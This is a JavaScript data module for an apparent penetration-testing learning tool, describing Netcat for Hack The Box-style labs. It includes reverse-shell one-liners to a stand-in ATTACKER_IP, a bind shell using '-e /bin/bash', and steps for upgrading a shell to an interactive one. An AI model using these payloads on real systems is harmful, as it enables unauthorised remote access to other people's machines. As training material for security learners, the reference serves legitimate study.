// NullPath Tool — Netcat (Tier 1 Depth Upgrade)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'netcat', name: 'Netcat', category: ToolCategory.PIVOTING, tier: ToolTier.TIER_1,
  platforms: ['Linux', 'Windows', 'macOS'], website: null, github: null,
  attackPhases: [AttackPhase.FOOTHOLD, AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'The "Swiss army knife" of networking — read/write TCP/UDP connections.',
    longDescription: 'Netcat (nc) is a simple utility that reads and writes data across network connections using TCP or UDP. Despite its simplicity, it\'s indispensable for catching reverse shells, transferring files, port scanning, and creating ad-hoc network services. Two main variants: GNU netcat (nc) and ncat (from Nmap project, with SSL support).',
    keyCapabilities: [
      'Reverse and bind shell listener', 'File transfer', 'Port scanning', 'Banner grabbing',
      'Network debugging', 'Port forwarding', 'Chat server', 'UDP support',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'Pre-installed as nc, ncat', notes: '' }], verifyCommand: 'nc -h', requiredPrivileges: 'None (except binding to ports < 1024)' },
  coreConcepts: [
    { name: 'Flags', items: [
      { flag: '-l', name: 'Listen', description: 'Listen mode (server)', difficulty: Difficulty.BEGINNER },
      { flag: '-v', name: 'Verbose', description: 'Show connection info', difficulty: Difficulty.BEGINNER },
      { flag: '-n', name: 'No DNS', description: 'Skip DNS resolution (faster)', difficulty: Difficulty.BEGINNER },
      { flag: '-p', name: 'Port', description: 'Specify port number', difficulty: Difficulty.BEGINNER },
      { flag: '-e', name: 'Execute', description: 'Execute program on connect (not all versions)', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-u', name: 'UDP', description: 'Use UDP instead of TCP', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-w', name: 'Timeout', description: 'Connection timeout in seconds', difficulty: Difficulty.BEGINNER },
      { flag: '-z', name: 'Zero I/O', description: 'Port scanning mode (no data)', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'Catch Reverse Shell (Most Common Use)', command: 'nc -lvnp 4444', explanation: 'Listen on port 4444 for incoming reverse shell connections. This is the first command in every engagement.', output: 'listening on [any] 4444 ...\nconnect to [10.10.14.x] from (UNKNOWN) [10.10.10.x] 48320\nid\nuid=33(www-data) gid=33(www-data)', nextStep: 'Upgrade to fully interactive shell: python3 -c \'import pty;pty.spawn("/bin/bash")\'' },
    { title: 'Bind Shell', command: '# Target:\nnc -lvnp 4444 -e /bin/bash\n\n# Attacker:\nnc TARGET_IP 4444', explanation: 'Target opens a shell listener. You connect to it. Less common because firewalls block inbound.' },
    { title: 'Banner Grabbing', command: 'nc -vn 10.10.10.x 80', explanation: 'Connect to a port and read the service banner. Quick fingerprinting.' },
    { title: 'File Transfer', command: '# Receiver:\nnc -lvnp 9001 > received_file\n\n# Sender:\nnc RECEIVER_IP 9001 < file_to_send', explanation: 'Simple file transfer when curl/wget aren\'t available.' },
  ],
  intermediateUsage: [
    { title: 'Reverse Shell One-Liners', command: '# Bash:\nbash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\n\n# Python:\npython3 -c \'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")\'', explanation: 'Common reverse shell payloads to use with nc listener.' },
    { title: 'Upgrade Shell to Interactive', command: '# In nc shell:\npython3 -c \'import pty;pty.spawn("/bin/bash")\'\n# Ctrl+Z\nstty raw -echo; fg\nexport TERM=xterm', explanation: 'Upgrade dumb shell to fully interactive TTY. Essential for sudo, vim, tab-completion.', tips: ['If python3 not available: script /dev/null -c bash', 'Or: python -c \'import pty;pty.spawn("/bin/bash")\''] },
    { title: 'Port Scan', command: 'nc -zvn 10.10.10.x 1-1000 2>&1 | grep open', explanation: 'Quick port scan when nmap isn\'t available on the target.' },
  ],
  htbRecipes: [
    { name: 'Web Shell → Reverse Shell', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'nc -lvnp 4444', description: 'Start listener on attacker' },
      { step: 2, command: 'Trigger reverse shell payload on target (via web shell, RCE, etc.)', description: 'Payload connects back to you' },
      { step: 3, command: 'python3 -c \'import pty;pty.spawn("/bin/bash")\'', description: 'Upgrade to interactive shell' },
    ], seenIn: ['Every HTB machine with RCE'] },
  ],
  commonMistakes: [
    { mistake: 'Not upgrading the shell', why: 'Raw nc shells can\'t use sudo, vim, arrow keys, or tab-completion.', fix: 'Always upgrade: python3 pty.spawn → Ctrl+Z → stty raw -echo; fg → export TERM=xterm.' },
    { mistake: 'Using wrong nc version', why: 'GNU nc has -e flag, OpenBSD nc doesn\'t. Payloads differ.', fix: 'Check version: nc -h. Use bash TCP redirect as fallback: bash -i >& /dev/tcp/IP/PORT 0>&1.' },
    { mistake: 'Forgetting to open firewall for listener', why: 'nc listens but target can\'t connect back through firewall.', fix: 'On Kali: sudo ufw allow 4444. On HTB: tun0 interface bypasses most restrictions.' },
  ],
  seeAlso: { tools: ['socat', 'chisel', 'pwncat-cs', 'rlwrap'], technologies: [], externalLinks: [{ name: 'Reverse Shell Cheat Sheet', url: 'https://www.revshells.com' }] },
};
